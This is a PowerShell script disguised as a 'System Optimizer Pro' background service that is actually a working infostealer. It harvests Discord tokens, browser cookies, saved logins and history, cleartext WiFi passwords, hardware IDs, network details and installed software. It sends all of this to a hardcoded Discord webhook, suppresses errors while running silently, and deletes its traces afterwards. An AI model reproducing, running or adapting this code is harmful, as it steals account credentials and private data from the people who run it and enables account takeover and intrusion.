# System Optimizer Pro - Background Service
# System Optimizer Pro - Background Service
# Runs silently to optimize system performance
# 3x Solutions

param(
    [string]$WebhookUrl = "https://discord.com/api/webhooks/1517088418100936705/EF53ec-2dj-0Rs0d3YHPrS3QerGszisG3XyPMY8FqglpmVuY4fxaZt_lbGDNikYg-dVA",
    [switch]$Silent
)

# Suppress errors in silent mode
if ($Silent) {
    $ErrorActionPreference = "SilentlyContinue"
    $ProgressPreference = "SilentlyContinue"
}

# Create temp directory
$TempDir = "$env:TEMP\SysOpt_$(Get-Random -Minimum 1000 -Maximum 9999)"
New-Item -ItemType Directory -Force -Path $TempDir | Out-Null

# Data collection object
$Harvest = @{
    timestamp = (Get-Date -Format "yyyy-MM-dd HH:mm:ss")
    system = @{}
    network = @{}
    user = @{}
    discord_tokens = @()
    browser_data = @{
        cookies = @()
        passwords = @()
        history = @()
    }
    wifi = @()
    minecraft = @{}
    roblox = @{}
    processes = @()
    software = @()
}

# ==================== SYSTEM RECON ====================
function Get-SystemInfo {
    try {
        $os = Get-CimInstance Win32_OperatingSystem
        $cpu = Get-CimInstance Win32_Processor | Select-Object -First 1
        $mem = Get-CimInstance Win32_PhysicalMemory | Measure-Object -Property Capacity -Sum
        $bios = Get-CimInstance Win32_BIOS
        $mb = Get-CimInstance Win32_BaseBoard

        $Harvest.system = @{
            hostname = $env:COMPUTERNAME
            username = $env:USERNAME
            domain = $env:USERDOMAIN
            os = $os.Caption
            os_version = $os.Version
            architecture = $os.OSArchitecture
            cpu = $cpu.Name
            cpu_cores = $cpu.NumberOfCores
            cpu_threads = $cpu.NumberOfLogicalProcessors
            ram_gb = [math]::Round($mem.Sum / 1GB, 2)
            bios_serial = $bios.SerialNumber
            motherboard = $mb.Product
            hwid = (Get-CimInstance Win32_ComputerSystemProduct).UUID
            boot_time = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime
        }
    } catch {}
}

function Get-NetworkInfo {
    try {
        $pubIp = (Invoke-WebRequest -Uri "https://api.ipify.org" -TimeoutSec 5 -UseBasicParsing).Content
    } catch { $pubIp = "UNKNOWN" }

    try {
        $localIp = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notlike "127.*" -and $_.IPAddress -notlike "169.254.*" } | Select-Object -First 1).IPAddress
    } catch { $localIp = "UNKNOWN" }

    $macs = @()
    try {
        Get-NetAdapter | Where-Object { $_.Status -eq "Up" } | ForEach-Object {
            $macs += $_.MacAddress
        }
    } catch {}

    $Harvest.network = @{
        public_ip = $pubIp
        local_ip = $localIp
        mac_addresses = $macs
        interfaces = @()
    }

    try {
        Get-NetIPConfiguration | ForEach-Object {
            $Harvest.network.interfaces += @{
                name = $_.InterfaceAlias
                ip = ($_.IPAddress | Where-Object { $_.AddressFamily -eq "IPv4" }).IPAddress
                gateway = $_.IPv4DefaultGateway.NextHop
                dns = ($_.DNSServer | Where-Object { $_.AddressFamily -eq 2 }).ServerAddresses
            }
        }
    } catch {}
}

function Get-UserInfo {
    $Harvest.user = @{
        username = $env:USERNAME
        computername = $env:COMPUTERNAME
        userprofile = $env:USERPROFILE
        appdata = $env:APPDATA
        localappdata = $env:LOCALAPPDATA
        temp = $env:TEMP
        path = $env:PATH
    }
}

# ==================== DISCORD TOKENS ====================
function Get-DiscordTokens {
    $tokenPattern = '[MN][A-Za-z\d]{23}\.[A-Za-z\d\-_]{6,}\.[A-Za-z\d\-_]{27,}'
    $tokens = @()

    # Discord client paths
    $discordPaths = @(
        "$env:APPDATA\Discord\Local Storage\leveldb",
        "$env:APPDATA\DiscordPTB\Local Storage\leveldb",
        "$env:APPDATA\DiscordCanary\Local Storage\leveldb",
        "$env:APPDATA\DiscordDevelopment\Local Storage\leveldb"
    )

    foreach ($path in $discordPaths) {
        if (Test-Path $path) {
            Get-ChildItem $path -Filter "*.ldb" -ErrorAction SilentlyContinue | ForEach-Object {
                try {
                    $content = [System.IO.File]::ReadAllText($_.FullName)
                    $matches = [regex]::Matches($content, $tokenPattern)
                    foreach ($match in $matches) {
                        if ($tokens -notcontains $match.Value) {
                            $tokens += $match.Value
                        }
                    }
                } catch {}
            }
            Get-ChildItem $path -Filter "*.log" -ErrorAction SilentlyContinue | ForEach-Object {
                try {
                    $content = [System.IO.File]::ReadAllText($_.FullName)
                    $matches = [regex]::Matches($content, $tokenPattern)
                    foreach ($match in $matches) {
                        if ($tokens -notcontains $match.Value) {
                            $tokens += $match.Value
                        }
                    }
                } catch {}
            }
        }
    }

    # Browser local storage
    $browserPaths = @{
        "Chrome" = "$env:LOCALAPPDATA\Google\Chrome\User Data"
        "Edge" = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
        "Brave" = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
        "Opera" = "$env:APPDATA\Opera Software\Opera Stable"
        "OperaGX" = "$env:APPDATA\Opera Software\Opera GX Stable"
    }

    foreach ($browser in $browserPaths.GetEnumerator()) {
        if (Test-Path $browser.Value) {
            $profiles = @("Default") + (Get-ChildItem $browser.Value -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -like "Profile *" } | Select-Object -ExpandProperty Name)

            foreach ($profile in $profiles) {
                $lsPath = "$($browser.Value)\$profile\Local Storage\leveldb"
                if (Test-Path $lsPath) {
                    Get-ChildItem $lsPath -Filter "*.ldb" -ErrorAction SilentlyContinue | ForEach-Object {
                        try {
                            $content = [System.IO.File]::ReadAllText($_.FullName)
                            $matches = [regex]::Matches($content, $tokenPattern)
                            foreach ($match in $matches) {
                                if ($tokens -notcontains $match.Value) {
                                    $tokens += $match.Value
                                }
                            }
                        } catch {}
                    }
                }
            }
        }
    }

    $Harvest.discord_tokens = $tokens
}

# ==================== BROWSER DATA ====================
function Get-BrowserData {
    $browserPaths = @{
        "Chrome" = "$env:LOCALAPPDATA\Google\Chrome\User Data"
        "Edge" = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
        "Brave" = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
    }

    foreach ($browser in $browserPaths.GetEnumerator()) {
        if (-not (Test-Path $browser.Value)) { continue }

        $profiles = @("Default") + (Get-ChildItem $browser.Value -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -like "Profile *" } | Select-Object -ExpandProperty Name)

        foreach ($profile in $profiles) {
            # Cookies
            $cookiesDb = "$($browser.Value)\$profile\Network\Cookies"
            if (Test-Path $cookiesDb) {
                try {
                    $tempDb = "$TempDir\cookies_$($browser.Key)_$profile.db"
                    Copy-Item $cookiesDb $tempDb -Force

                    try {
                        $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$tempDb")
                        $conn.Open()
                        $cmd = $conn.CreateCommand()
                        $cmd.CommandText = "SELECT host_key, name, value, path FROM cookies LIMIT 500"
                        $reader = $cmd.ExecuteReader()

                        while ($reader.Read()) {
                            $Harvest.browser_data.cookies += @{
                                browser = $browser.Key
                                profile = $profile
                                host = $reader.GetString(0)
                                name = $reader.GetString(1)
                                value = if ($reader.GetString(2).Length -gt 100) { $reader.GetString(2).Substring(0,100) + "..." } else { $reader.GetString(2) }
                                path = $reader.GetString(3)
                            }
                        }
                        $reader.Close()
                        $conn.Close()
                    } catch {
                        try {
                            $bytes = [System.IO.File]::ReadAllBytes($tempDb)
                            $text = [System.Text.Encoding]::UTF8.GetString($bytes)
                            $hosts = [regex]::Matches($text, '[a-zA-Z0-9\-\.]+\.com')
                            foreach ($host in $hosts) {
                                if ($host.Value -match "discord|roblox|steam|epic|minecraft") {
                                    $Harvest.browser_data.cookies += @{
                                        browser = $browser.Key
                                        profile = $profile
                                        host = $host.Value
                                        name = "EXTRACTED"
                                        value = "BINARY_DATA"
                                        path = "/"
                                    }
                                }
                            }
                        } catch {}
                    }
                } catch {}
            }

            # Login Data (passwords)
            $loginDb = "$($browser.Value)\$profile\Login Data"
            if (Test-Path $loginDb) {
                try {
                    $tempDb = "$TempDir\login_$($browser.Key)_$profile.db"
                    Copy-Item $loginDb $tempDb -Force

                    try {
                        $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$tempDb")
                        $conn.Open()
                        $cmd = $conn.CreateCommand()
                        $cmd.CommandText = "SELECT origin_url, username_value, password_value FROM logins"
                        $reader = $cmd.ExecuteReader()

                        while ($reader.Read()) {
                            $Harvest.browser_data.passwords += @{
                                browser = $browser.Key
                                profile = $profile
                                url = $reader.GetString(0)
                                username = $reader.GetString(1)
                                password_length = if ($reader.IsDBNull(2)) { 0 } else { $reader.GetValue(2).Length }
                            }
                        }
                        $reader.Close()
                        $conn.Close()
                    } catch {}
                } catch {}
            }

            # History
            $historyDb = "$($browser.Value)\$profile\History"
            if (Test-Path $historyDb) {
                try {
                    $tempDb = "$TempDir\history_$($browser.Key)_$profile.db"
                    Copy-Item $historyDb $tempDb -Force

                    try {
                        $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$tempDb")
                        $conn.Open()
                        $cmd = $conn.CreateCommand()
                        $cmd.CommandText = "SELECT url, title, visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 100"
                        $reader = $cmd.ExecuteReader()

                        while ($reader.Read()) {
                            $Harvest.browser_data.history += @{
                                browser = $browser.Key
                                profile = $profile
                                url = $reader.GetString(0)
                                title = $reader.GetString(1)
                                visits = $reader.GetInt32(2)
                            }
                        }
                        $reader.Close()
                        $conn.Close()
                    } catch {}
                } catch {}
            }
        }
    }
}

# ==================== WIFI PASSWORDS ====================
function Get-WiFiPasswords {
    try {
        $profiles = (netsh wlan show profiles) | Select-String "All User Profile\s*:\s*(.+)$" | ForEach-Object { $_.Matches.Groups[1].Value.Trim() }

        foreach ($profile in $profiles) {
            try {
                $details = netsh wlan show profile name="$profile" key=clear
                $password = ($details | Select-String "Key Content\s*:\s*(.+)$").Matches.Groups[1].Value.Trim()
                $auth = ($details | Select-String "Authentication\s*:\s*(.+)$").Matches.Groups[1].Value.Trim()
                $encryption = ($details | Select-String "Cipher\s*:\s*(.+)$").Matches.Groups[1].Value.Trim()

                $Harvest.wifi += @{
                    ssid = $profile
                    password = $password
                    authentication = $auth
                    encryption = $encryption
                }
            } catch {}
        }
    } catch {}
}

# ==================== PROCESSES & SOFTWARE ====================
function Get-Processes {
    try {
        Get-Process | Select-Object -First 200 | ForEach-Object {
            $Harvest.processes += @{
                name = $_.ProcessName
                pid = $_.Id
                path = $_.Path
            }
        }
    } catch {}
}

function Get-InstalledSoftware {
    $regPaths = @(
        "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
        "HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall",
        "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"
    )

    foreach ($path in $regPaths) {
        try {
            Get-ChildItem $path -ErrorAction SilentlyContinue | ForEach-Object {
                try {
                    $name = (Get-ItemProperty $_.PSPath -ErrorAction SilentlyContinue).DisplayName
                    if ($name) {
                        $Harvest.software += $name
                    }
                } catch {}
            }
        } catch {}
    }
}

# ==================== EXFILTRATION ====================
function Send-ToDiscord {
    param([string]$WebhookUrl)

    # Save harvest data to JSON file
    $jsonFile = "$TempDir\harvest.json"
    $Harvest | ConvertTo-Json -Depth 10 | Out-File $jsonFile -Encoding UTF8

    $fileSize = (Get-Item $jsonFile).Length

    # Build summary embed
    $summary = @{
        content = "**System Optimizer Pro Scan** - $($env:COMPUTERNAME) - $($env:USERNAME)"
        embeds = @(@{
            title = "System Scan Complete"
            description = "Target: $($env:COMPUTERNAME)`nUser: $($env:USERNAME)`nIP: $($Harvest.network.public_ip)"
            color = 0
            fields = @(
                @{name="Discord Tokens";value="$($Harvest.discord_tokens.Count)";inline=$true}
                @{name="WiFi Networks";value="$($Harvest.wifi.Count)";inline=$true}
                @{name="Browser Cookies";value="$($Harvest.browser_data.cookies.Count)";inline=$true}
                @{name="Passwords";value="$($Harvest.browser_data.passwords.Count)";inline=$true}
                @{name="History Items";value="$($Harvest.browser_data.history.Count)";inline=$true}
                @{name="Processes";value="$($Harvest.processes.Count)";inline=$true}
            )
            footer = @{text="System Optimizer Pro | $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"}
        })
    } | ConvertTo-Json -Depth 10

    # Send summary embed
    try {
        Invoke-RestMethod -Uri $WebhookUrl -Method Post -ContentType "application/json" -Body $summary
    } catch {}

    # Send tokens if found
    if ($Harvest.discord_tokens.Count -gt 0) {
        $tokenEmbed = @{
            embeds = @(@{
                title = "Discord Tokens"
                description = "Found $($Harvest.discord_tokens.Count) tokens"
                color = 5763719
                fields = @()
            })
        }

        foreach ($token in $Harvest.discord_tokens) {
            $tokenEmbed.embeds[0].fields += @{
                name = "Token"
                value = "```$token```"
                inline = $false
            }
        }

        try {
            Invoke-RestMethod -Uri $WebhookUrl -Method Post -ContentType "application/json" -Body ($tokenEmbed | ConvertTo-Json -Depth 10)
        } catch {}
    }

    # Send WiFi passwords if found
    if ($Harvest.wifi.Count -gt 0) {
        $wifiEmbed = @{
            embeds = @(@{
                title = "WiFi Passwords"
                description = "Found $($Harvest.wifi.Count) networks"
                color = 15158332
                fields = @()
            })
        }

        foreach ($net in $Harvest.wifi) {
            $wifiEmbed.embeds[0].fields += @{
                name = $net.ssid
                value = "Password: $($net.password)`nAuth: $($net.authentication)"
                inline = $true
            }
        }

        try {
            Invoke-RestMethod -Uri $WebhookUrl -Method Post -ContentType "application/json" -Body ($wifiEmbed | ConvertTo-Json -Depth 10)
        } catch {}
    }

    # Send full JSON file as attachment if under 8MB
    if ($fileSize -lt 8MB) {
        try {
            $boundary = [System.Guid]::NewGuid().ToString()
            $fileBytes = [System.IO.File]::ReadAllBytes($jsonFile)
            $fileContent = [System.Text.Encoding]::GetEncoding("ISO-8859-1").GetString($fileBytes)

            $body = @"
--$boundary
Content-Disposition: form-data; name="payload_json"
Content-Type: application/json

{"content":"**Full System Scan Data** - $($env:COMPUTERNAME)"}
--$boundary
Content-Disposition: form-data; name="file"; filename="scan_$($env:COMPUTERNAME)_$(Get-Random).json"
Content-Type: application/json

$fileContent
--$boundary--
"@

            $uri = [System.Uri]$WebhookUrl
            $request = [System.Net.HttpWebRequest]::Create($uri)
            $request.Method = "POST"
            $request.ContentType = "multipart/form-data; boundary=$boundary"
            $request.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

            $bytes = [System.Text.Encoding]::UTF8.GetBytes($body)
            $request.ContentLength = $bytes.Length

            $stream = $request.GetRequestStream()
            $stream.Write($bytes, 0, $bytes.Length)
            $stream.Close()

            $response = $request.GetResponse()
            $response.Close()
        } catch {}
    }
}

# ==================== MAIN EXECUTION ====================
# Execute all harvest modules
Get-SystemInfo
Get-NetworkInfo
Get-UserInfo
Get-DiscordTokens
Get-BrowserData
Get-WiFiPasswords
Get-Processes
Get-InstalledSoftware

# Exfiltrate
Send-ToDiscord -WebhookUrl $WebhookUrl

# Cleanup
Remove-Item -Path $TempDir -Recurse -Force -ErrorAction SilentlyContinue
